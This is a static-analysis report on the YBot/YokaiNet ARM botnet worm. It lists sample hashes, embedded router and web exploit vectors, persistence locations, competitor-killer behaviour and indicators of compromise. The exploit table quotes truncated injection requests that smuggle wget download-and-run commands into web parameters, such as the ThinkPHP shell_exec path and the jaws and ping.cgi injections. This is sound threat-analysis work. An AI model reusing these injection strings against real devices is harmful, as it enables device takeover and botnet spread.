# 56 — YBot / YokaiNet: ARM bot with multi-exploit scanner and competitor killer

Static analysis only (2026-12-22): no sample was executed and no server was contacted.

## Samples

| File | Size | SHA-256 |
|---|---:|---|
| `36a1c77e0f5b1918_http_ax1fTUCN5iyx7ARj584fO7RKbp8k3B2nvUDxeUPrOReAxE2m` | 551248 B | `36a1c77e0f5b19188e525e414ccf748a2892de6a66a2aef116b726183423f2e7` |
| `9b4a557c82914a05_http_ax1fTUCN5iyx7ARj584fO7RKbp8k3B2nvUDxeUPrOReAxE2m` | 546656 B | `9b4a557c82914a0577c55bbe1c8fdd7fbfe4ced3ba971b60f088dd7d37c543bd` |

The file name on the sensor (`ax1fTUCN…`) is the random path with which the attacker served the binary from `net[.]zongkun[.]cc`. Below: **A** = `36a1c77e…` (551,248 B), **B** = `9b4a557c…` (546,656 B).

## What it is

32-bit ARM EABI5 ELF, static, stripped (glibc linked in). The code uses the names **YBot** (killer: `(YBot/Killer) >> killed rival pid=%d exe=%s cmd=%s`) and **YokaiNet** (service `yokainet`, description "YokaiNet Agent"). It is a Mirai-style bot/worm: it scans the Internet with one job per exploit and makes targets download its own binary from a payload server.

## Embedded exploits (paths and vectors in the strings)

| Vector | Request | Tag in the command |
|---|---|---|
| ThinkPHP RCE | `/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=shell_exec…` | `thinkphp.se…` (file `/tmp/.YBot`) |
| Linksys/Cisco `tmUnblock.cgi` | `POST /tmUnblock.cgi` with `cd /tmp; … YkNet.mpsl … asus.selfrep` | `asus.selfrep` |
| D-Link HNAP | `POST /HNAP1/` with `SOAPAction …/HNAP1/` + command | `hnap.selfrep` (`YkNet.mips`) |
| GPON | `POST /GponForm/diag_Form?images/` | — |
| "jaws" DVR | `GET /shell?cd+/tmp;rm+-rf+*;wget+…` | file `/tmp/jaws` |
| `ping.cgi` | `GET /ping.cgi?pingIpAddress=google.fr;wget…` | file `/tmp/jno` |
| Realtek UPnP | `POST /picsdesc.xml` (AddPortMapping, description "syncthing") | `adb` in `/var/dev` |
| Huawei | `POST /ctrlt/DeviceUpgrade_1` | — |
| TR-064 (port 7547) | `POST /UD/act?1` SetNTPServers, `User-Agent: r00ts3c-owned-you` | — |
| Zyxel/Billion | `XWebPageName=diag&diag_action=ping…` | file `/tmp/gaf` |
| ViewLog.asp, others | `POST /cgi-bin/ViewLog.asp` | — |

Each command downloads a long random path (64+ characters) from `net[.]zongkun[.]cc` and saves it as `YkNet.arm7`, `YkNet.mpsl`, `YkNet.mips`, `.YBot` etc. This indicates builds for multiple architectures on the same server, but only the ARM one was captured here.

## Persistence (only in A)

Copies itself to `/usr/local/bin/.ybotd`, `/var/tmp/.ybotd` or `/tmp/.ybotd`, PID file `/var/tmp/.ybotd.pid`, and restarts from: crontab (`/var/spool/cron/crontabs/root`, `/etc/cron.d/yokainet`, `@reboot`), systemd unit `yokainet.service` (`Environment=YOKAINET_NO_DAEMON=1`), SysV script `S99yokainet` and `/etc/init.d/yokainet`, OpenRC `/etc/runlevels/default/yokainet`, `/etc/local.d/yokainet.start`. **B** contains only 3 of the 16 occurrences of `yokainet` found in A: it is the version without these installers.

## Killer and instance control

The killer looks for processes whose executable is in `/tmp`, `/dev/shm` or `(deleted)` and terminates them; the strings include a list of legitimate process names (`agent`, `supervisor`, `docker`, `containerd`, `dbused`, `httpd`, `telnetd`…) that looks like a whitelist (hypothesis: the logic was not fully reconstructed). `main` attempts `connect` and then `bind/listen` on `127.0.0.1:41937` to avoid duplicate instances (hypothesis). There is another string with a static key `YokaiNet-Key-…` passed to a helper function (`0x1fbe0`) before the main loop; the value is not reproduced and its purpose is undetermined.

## Command and control

**Not found.** No C2 hosts or IPs appear in the binary, only the payload server. The observed behavior is that of a self-propagating worm; a command channel might be encrypted or absent. Not verified.

## Relationships

The payload of `kworkerd-rcu` in folder 48 (decrypted today) has scanners with the same vector names (`dlink`, `gpon80/443`, `hnap`, `huawei`, `jaws`, `realtek`, `thinkphp`, `tr064`, `zyxel`). However, the payload server and file names differ (`net[.]zongkun[.]cc` versus `78[.]154[.]103[.]33`). Hypothesis of shared code or kit: not proven.

## Decompilation

| File | Contents |
|---|---|
| `decompiled/ybot_app.c` | 114 application-code functions (addresses `0x10000`–`0x21000`) of A |
| `decompiled/ybot_full.c.xz` | all 882 functions (includes the static libc), compressed with `xz -9e` |
| `decompiled/ybot.function_index.tsv` | address, lines, name |

## IOC

`net[.]zongkun[.]cc` (payload host); files `/tmp/.YBot`, `/tmp/YkNet.*`, `/usr/local/bin/.ybotd`, `/var/tmp/.ybotd`, `/etc/init.d/yokainet`; `User-Agent: r00ts3c-owned-you`; `127[.]0[.]0[.]1:41937`.

## Limitations

Stripped binaries; unnamed functions (`FUN_…`). Only the ARM build was captured. Nothing was downloaded from `net[.]zongkun[.]cc`. The command channel was not identified.
